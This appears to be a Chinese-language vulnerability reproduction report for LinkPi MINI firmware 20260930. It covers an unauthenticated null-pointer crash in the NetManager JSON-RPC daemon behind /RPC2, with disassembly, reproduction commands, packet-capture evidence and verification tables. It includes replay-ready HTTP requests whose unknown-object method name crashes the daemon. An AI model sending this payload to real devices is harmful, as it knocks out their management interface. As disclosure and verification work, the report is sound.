# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi MINI 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi MINI（HiSilicon HI3516CV610，ARM32 musl，PHP 7.3.29），固件 build **20260930**
  （镜像 digest：`sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`）
- 组件：`/link/bin/NetManager`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `/usr/lib/libLinkBase.so.1.0.0`（ARM32 EABI5 musl，236,576 字节，sha256 `5cb4f69137c863459a411346c22a421dfedf1bffb02784eb3d19abb84887787d`，MINI 20260930 自己的构建，not stripped；与 ENCS1/ENC1V3 的 `5ad6d924…`、ENC1/ENCSH 的 `5768db33…` 均不同）的 `JsonRPCServer::call`（MINI 地址 0x210c8，长 0x750）把 method 拆成 `object.function`；`0x21200` `QMapData<QString,QObject*>::findNode` 查 object，`0x21208` `beq 0x21716`（找不到 object）→ 走「插入默认值」分支：`0x2175a`..`0x21766` `createNode` 插入该未知 object 名，value 为 **NULL `QObject*`**（`0x2178a` `movs r3,#0`、`0x2178c` `str r3,[r2,#0x10]`）→ `b 0x21212`；`0x21212` `ldr r0,[sp,#0x68]`（`0x21204` 在 `findNode` 返回 0 时已 `str r0,[sp,#0x68]`，即 NULL）→ `0x21214` `ldr r3,[r0]` **空指针解引用 → SIGSEGV**。
  - nginx `web.conf`（由 `nginx.conf:110` `include /usr/nginx/conf/web.conf;`）把 `/RPC2` 反代到 127.0.0.1:6002 且不做鉴权。
  - MINI 没有 `/link/bin/Monitor`（`/RPC6` 无后端）；本条是同一缺陷的 NetManager 入口（`/RPC2`→`/link/bin/NetManager`）。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未登记的 object 前缀（如 `rpcz_<hex>.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后请求返回 502。
- 可观察现象（实测）：
  - 基线：`POST /RPC2` `net.getState` → HTTP 200 JSON-RPC result（`gw: eth0`，NetManager 注册了 `net` 对象）。
  - 对照：`net.no_such_function_zz`（已知 object `net`、未知 function）→ HTTP 200 `{"result": null}`，daemon 存活。
  - 触发：`rpcz_8d00932e.no_such_method` → HTTP 502 Bad Gateway；再次 `net.getState` 仍 502（daemon 已退出；容器内 `ps` 检查 NetManager 进程已不在）。
  - 对照：`GET /dashboard.php` 触发前后均 302 `/login.php`（nginx + php-fpm 不受影响）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `fcae21a16ecc614d3e3b7325bd630b928d17429b4ae9018cdf7356292fbb788e`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真实固件 `/link/shell/init.sh` 拉起 `/link/bin/NetManager &`，
  `app.sh` 的 `default_programs` 也保留它）。本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx）没有自动拉起任何 daemon，
  因此**在实验容器内按固件启动方式手工启动它**（不改镜像、不加特权、不发布新端口）：
  `docker exec -d linkpi_mini_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'`。
- 边界（如实记录，影响定级）：真实设备上 `app.sh` 的 `start_monitor` 循环每 3 秒会拉起被杀掉的 daemon，
  单次请求造成的是「一次进程崩溃 + 约 3 秒以上的 RPC 不可用窗口」；持续 DoS 需要攻击者反复发请求。
  实验容器 `entry.sh` 未运行 `app.sh`，本次实测中 NetManager 保持死亡（502 持续）；复核时用 `docker exec` 重新拉起了 daemon。
- 与既有条目的关系：MINI 的 `/RPC6`（→ Monitor）无后端（rootfs 无 Monitor）；
  `VULN-netmanager-rpc-cmd-injection` 打的是 NetManager 的命令注入（`net.update` + `net.onNewEvent`，PASS）。本条是 NetManager 的崩溃面（`/RPC2` 未知对象）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、
  `/RPC6`→7020 Monitor（MINI 无）、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个做崩溃实测；
  MINI 上存在的 vendor daemon 有 Encoder/NetManager/PortCtrl/OLED/Logger（无 Monitor/PTZ/mqtt）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- 固件/镜像（本轮 MINI 实测环境）：
  - 固件 `rootfs-mini-20260930.zip`（61,584,443 字节，与 HTTP Content-Length 一致，下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-mini-20260930.zip`，Last-Modified 2026-10-10）
  - zip sha256：`9a2dbeab3fc7876ae4b152a8e6fbae49ade0c923e8c6f44f0eb218fe08580c05`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 119611130）sha256：`a1303a4506966d68ee98caaa8a2b6d244b097830b2828f7ff33d0a838adb6d9b`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位。
  - 镜像 `linkpi-mini:20260930`，digest `sha256:2ef676263a0810695bf1abf93047b45ce28a7f54bf4f46be5b46575f6d16c15f`；
    `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck；`docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 58036）。
  - 实测：nginx/1.22.1 + nginx-http-flv-module 1.2.4；`X-Powered-By: PHP/7.3.29`；php-fpm 以 root（`-R`）运行；
    厂商 BusyBox v1.34.1；`/etc/group` 里 gid 0 同时命名为 `audio`（`id` 显示 `gid=0(audio) groups=0(audio)`）。
  - 本条依赖的文件：`/link/bin/NetManager`（39,980 字节，sha256 `b59fc095a876d8dca435949affe994194a9c94e2ddaa548d8f84bec203c904fd`）、
    `/usr/lib/libLinkBase.so.1.0.0`（236,576 字节，sha256 `5cb4f69137c863459a411346c22a421dfedf1bffb02784eb3d19abb84887787d`，not stripped，含 `JsonRPCServer::call` 符号 0x210c8）、
    `/usr/nginx/conf/web.conf`（`location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }`；`nginx.conf:110` include 它）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 字节一致 → Web 层根因原样存在；`/usr/nginx/conf` 与 ENC1V3 逐字节一致；
  3. `libLinkBase.so.1.0.0` 是 MINI 自己的构建（`5cb4f691…`，`JsonRPCServer::call` 0x210c8，空指针解引用 0x21214），
     与 ENCS1/ENC1V3/ENC4S/DP01/UVC2 的 `5ad6d924…`（0x2e054/0x2e260）、ENC1/ENCSH 的 `5768db33…`（0x3078c/0x309b0）都不是同一构建 → 端点地址按 MINI 这份库核对；
  4. **没有 `/link/bin/Monitor`**（`/link/bin` 只有 Encoder/Logger/NetManager/OLED/PortCtrl/frpc/rtc/onvif；`app.sh` 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端；
  5. BusyBox **v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1）；**PHP 7.3.29**（ENC1/ENC1V3 为 8.0.28）且构建缺 `uniqid()`；
  6. 没有 `/link/script`（ENC1V3 有）；`service.json` 中 ndi/sls/frp/trans=false。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 `docker exec` 按固件方式启动 `/link/bin/NetManager`（`. /etc/profile; /qemu-arm-static /link/bin/NetManager`），
  不改镜像、不加特权、不发布新端口。触发后 daemon 退出，复核时为重跑 PoC 又按同一方式拉起一次。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_mini_20260930 linkpi-mini:20260930
PORT=$(docker port linkpi_mini_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_mini_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
# 手工抓包（tag 自定），记下 STARTED 行的 nonce
bash $KIT/scripts/capture-pcap.sh start mininm-<ts> --port "$PORT" --iface lo0 --max-secs 120
REPRO_NONCE=<nonce> python3 poc/VULN-jsonrpc-null-deref-netmanager-dos.py --target "http://127.0.0.1:$PORT"
bash $KIT/scripts/capture-pcap.sh stop mininm-<ts> --summary
bash $KIT/scripts/capture-pcap.sh archive mininm-<ts> evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap --force
bash $KIT/scripts/capture-pcap.sh discard mininm-<ts>
# 复核前先重新拉起 NetManager（触发已把它打崩）
docker exec -d linkpi_mini_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr2.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后，同一 nonce + 同一 pcap 让 repro-verify 重跑同一 PoC 并判定
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --nonce <nonce> --pcap evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap \
    --timeout 180 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

本次运行的实际值：nonce `RV-788421f1844e5d1b1f860b86`（抓包运行与复核运行同一个）；抓包 tag `mininm-1797738943-486`（`--port 58036 --iface lo0 --max-secs 120`）。

PoC 请求序列（本次抓包运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:58036`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。响应块为抓包中的状态行与响应头（略去 `Date` / `Transfer-Encoding` / `Connection` / `Expires` 等传输头）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-788421f1844e5d1b1f860b86
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
Content-Length: 3424

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "eth0": {
                "dev": "eth0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": true,
                "mac": "ae4ff637a6b4",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "gre0": {
                "dev": "gre0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "gretap0": {
                "dev": "gretap0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip6_vti0": {
                "dev": "ip6_vti0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip6gre0": {
                "dev": "ip6gre0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip6tnl0": {
                "dev": "ip6tnl0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "ip_vti0": {
                "dev": "ip_vti0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            },
            "tunl0": {
                "dev": "tunl0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
                "type": "other"
            }
        }
    }
}
```


### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-788421f1844e5d1b1f860b86
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```


**关键响应**：

```http
HTTP/1.1 200 OK
Server: nginx/1.22.1
Content-Type: application/json
Content-Length: 58

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```


### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-788421f1844e5d1b1f860b86
Connection: close
```


**关键响应**：

```http
HTTP/1.1 302 Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/7.3.29
Set-Cookie: PHPSESSID=217a205dd61eef62732b820c547e5ba8; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: /login.php
```


### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃（0x21214 `ldr r3,[r0]`））

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-788421f1844e5d1b1f860b86
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_8d00932e.no_such_method", "params": []}
```


**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Server: nginx/1.22.1
Content-Type: text/html
Content-Length: 157

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```


### 第 5 步：复核：`POST /RPC2` `net.getState` 再请求 → 502（daemon 未恢复；容器内未运行 app.sh 守护循环）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-788421f1844e5d1b1f860b86
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```


**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Server: nginx/1.22.1
Content-Type: text/html
Content-Length: 157

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```


### 第 6 步：对照：触发后 `GET /dashboard.php` 仍 302（nginx + php-fpm 不受影响，只有 RPC daemon 退出）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-788421f1844e5d1b1f860b86
Connection: close
```


**关键响应**：

```http
HTTP/1.1 302 Found
Server: nginx/1.22.1
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/7.3.29
Set-Cookie: PHPSESSID=643e6f18dda43d86603bbcabdc1f2f62; path=/
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: /login.php
```



## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `fcae21a16ecc614d3e3b7325bd630b928d17429b4ae9018cdf7356292fbb788e`
- nonce：`RV-788421f1844e5d1b1f860b86`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58036`（宿主发布端口），tag `mininm-1797738943-486`，状态目录 `~/.cache/vuln-repro-capture/`
- 本次复核 PoC 检查项（`repro-verify.sh --nonce RV-788421f1844e5d1b1f860b86 --pcap evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap` 输出，原样；该次重跑用的未知对象为 `rpcz_e63551ad.no_such_method`，与抓包运行的 `rpcz_8d00932e.no_such_method` 不同）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_e63551ad.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 抓包运行（tag `mininm-1797738943-486`，同一 PoC、同一 nonce）的 PoC 输出同样 6/6 PASS，证据行
  `REPRO_VERDICT: PASS baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_8d00932e.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected)`；
  MANIFEST 的 `evidence` 字段记录的是本次复核运行的输出（`rpcz_e63551ad`）。
- 容器内旁证（非 HTTP 判据）：触发后 `ps -eo comm | grep -i netman` 无结果（daemon 已退出）。
- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1。

## 6. 对照与判定标准

见 §5 检查项表：对照组（已注册对象 + 未知函数仍 200、Web UI 302、触发前后 dashboard 302）+ 触发（未知对象 → 502）+ 复核（daemon 未自行恢复）。HTTP 200 不单独作为成功依据：200/200/200/502/502/302 的序列与 daemon 存活/死亡一致。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端（Encoder/PortCtrl/OLED/Logger；MINI 无 mqtt/PTZ/Monitor）未逐个做崩溃实测。
- 真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起 NetManager 造成的恢复窗口未实测。
- 不同 `libLinkBase.so.1.0.0` 构建（ENCS1 `5ad6d924…`、ENC1/ENCSH `5768db33…`）下载有独立报告；本条只实测 MINI 构建（`5cb4f691…`）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项为 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 NetManager 命令注入条目：`/Users/xuan/SEC/chat/linkpi_mini_20260930/REPORT-VULN-netmanager-rpc-cmd-injection.md`
- 同批 NetManager 入口参考（ENCSH）：`/Users/xuan/SEC/chat/linkpi_encsh_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 同批 NetManager 入口参考（ENCS1）：`/Users/xuan/SEC/chat/linkpi_encs1_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- aarch64 参考：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 固件内文件：`/usr/lib/libLinkBase.so.1.0.0`、`/link/bin/NetManager`、`/usr/nginx/conf/web.conf`（`location /RPC2`）
